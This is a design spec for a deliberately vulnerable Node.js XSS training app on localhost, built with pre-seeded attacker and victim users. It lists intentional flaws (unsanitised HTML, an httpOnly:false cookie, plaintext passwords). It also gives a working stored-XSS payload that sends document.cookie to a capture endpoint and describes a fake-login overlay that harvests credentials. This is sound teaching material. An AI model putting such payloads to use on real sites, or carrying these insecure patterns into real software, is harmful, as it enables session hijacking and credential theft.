# XSS Learning Platform — Design Spec

**Date:** 2026-03-11
**Purpose:** Educational platform for learning Cross-Site Scripting (XSS) exploitation as part of a CyberSecurity AI Engineer curriculum.

---

## Overview

A deliberately vulnerable web app for hands-on XSS learning. Covers stored XSS, session hijacking, and credential hijacking via injected overlay. Two pre-seeded users (attacker + victim) simulate a real attack scenario from a single machine using two browser windows.

---

## Stack

- **Runtime:** Node.js + Express
- **Entry point:** `node server.js`
- **Storage:** In-memory (no DB required)
- **URL:** `http://localhost:3000`
- **No Docker, no Nginx** — plain Node.js only

---

## Project Structure

```
vulnerabilities/
├── server.js              # Entry point, Express setup, middleware
├── routes/
│   ├── auth.js            # /register, /login, /logout
│   └── posts.js           # /posts (XSS surface), /stolen (attacker view)
├── storage/
│   └── store.js           # In-memory users, sessions, posts
├── views/
│   ├── register.html
│   ├── login.html
│   └── posts.html         # Post feed + login form on same page
└── package.json
```

---

## Data Model (in-memory)

### Users
```js
{ id, username, password }  // password stored plaintext — intentionally insecure
```
Pre-seeded: `attacker` / `victim`

### Sessions
```js
{ sessionId → userId }  // simple map
```

### Posts
```js
{ id, authorId, content }  // content rendered raw — intentionally unsanitized
```

### Stolen Data
```js
{ cookies: [...], credentials: [...] }  // captured by attacker's injected scripts
```

---

## Pages & Routes

| Route | Description |
|---|---|
| `GET /register` | Register form |
| `POST /register` | Create account |
| `GET /login` | Login form |
| `POST /login` | Authenticate, set session cookie |
| `GET /logout` | Clear session |
| `GET /posts` | Post feed + login form (XSS surface) |
| `POST /posts` | Submit new post (no sanitization) |
| `GET /stolen` | Attacker view — captured cookies + credentials |
| `GET /stolen?cookie=...` | Endpoint hit by session hijack script |
| `GET /stolen?user=...&pass=...` | Endpoint hit by credential hijack script |

---

## Intentional Vulnerabilities

1. **No input sanitization** — post content rendered as raw HTML, enabling stored XSS
2. **`httpOnly: false`** on session cookie — JavaScript can read `document.cookie`
3. **Login form co-located with post feed** — injected scripts can attach listeners to the login form

---

## Attack Flows

### Flow 1 — Session Hijack
1. Attacker logs in, submits post:
   ```html
   <script>fetch('/stolen?cookie='+document.cookie)</script>
   ```
2. Attacker logs out
3. Victim logs in, visits `/posts` — script executes, sends victim's session cookie to `/stolen`
4. Attacker logs in, views `/stolen`, copies victim's session ID
5. Attacker sets cookie manually via DevTools — now authenticated as victim

### Flow 2 — Credential Hijack
1. Attacker logs in, submits post containing script that:
   - Injects a fake "session expired" login overlay onto the page
   - Attaches a submit listener to the fake form
   - On submit, sends credentials to `/stolen?user=...&pass=...`
2. Victim visits `/posts`, sees overlay, enters credentials
3. Attacker views `/stolen`, sees captured username + password

---

## Key Security Concepts Covered

| Concept | Notes |
|---|---|
| Stored XSS | Script persisted in memory, fires for every visitor |
| `httpOnly` flag | `false` = JS-readable cookie; `true` = blocks session hijack |
| Session hijacking | Works even when victim has 2FA enabled |
| Credential hijacking | Blocked by 2FA; only defense is preventing XSS |
| HTTPS / certificates | Irrelevant to XSS; injected script runs on real domain with real cert |

---

## Extensibility Seams

- **`storage/store.js`** — single file to swap for a real DB (SQLite, Postgres, etc.) in future exercises
- **`routes/`** — add `routes/reflected.js` for reflected XSS exercises without touching existing code

---

## Out of Scope (for now)

- Reflected XSS
- DOM-based XSS
- CSP (Content Security Policy)
- Real database
- HTTPS / TLS
- Any UI polish
